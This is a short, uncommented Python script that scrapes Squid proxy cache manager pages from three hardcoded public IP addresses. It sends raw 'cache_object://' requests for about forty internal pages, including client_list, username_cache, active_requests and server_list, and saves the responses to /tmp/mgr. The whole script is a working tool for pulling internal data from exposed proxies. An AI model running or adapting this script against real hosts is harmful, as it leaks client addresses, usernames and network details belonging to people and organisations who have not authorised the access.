import socket, os, json
IPS=['52.49.32.208','63.32.253.39','52.211.245.58']
PAGES=['menu','info','fqdncache','ipcache','objects','active_requests','client_list','username_cache','forward','counters','server_list','peer_select','storedir','mem','digest_stats','idns','store_digest','refresh','sbuf','5min','60min','utilization','histograms','cached_ssl_cert','pconn','filedescriptors','service_times','redirector','store_id','external_acl','http_headers','comm_epoll_incoming','squidaio_counts','diskd','vm_objects','io','store_log_tags','store_io','store_check_cachable_stats','store_queues']
os.makedirs('/tmp/mgr', exist_ok=True)
def mgr(ip, what, timeout=20, maxread=2000000):
    try:
        s=socket.create_connection((ip,80),timeout=4); s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8\r\nConnection: close\r\n\r\n'%what).encode())
        d=b''
        while True:
            x=s.recv(65536)
            if not x: break
            d+=x
            if len(d)>maxread: break
        s.close()
        head,_,body=d.partition(b'\r\n\r\n')
        line=head.split(b'\r\n')[0].decode('latin1') if head else 'EMPTY'
        return line, body
    except Exception as e:
        return 'ERR %s %s'%(type(e).__name__, str(e)[:60]), b''
for p in PAGES:
    line, body = mgr(IPS[0], p, 20)
    open('/tmp/mgr/%s'%p,'wb').write(body)
    print('PAGE',p,'|',line,'|',len(body),'|',body[:50].decode('utf8','replace').replace('\n',' ').replace('\r',''))
print('SRV', [(ip, mgr(ip,'info',10)[0], len(mgr(ip,'info',10)[1])) for ip in IPS[1:]])
print('DONE')
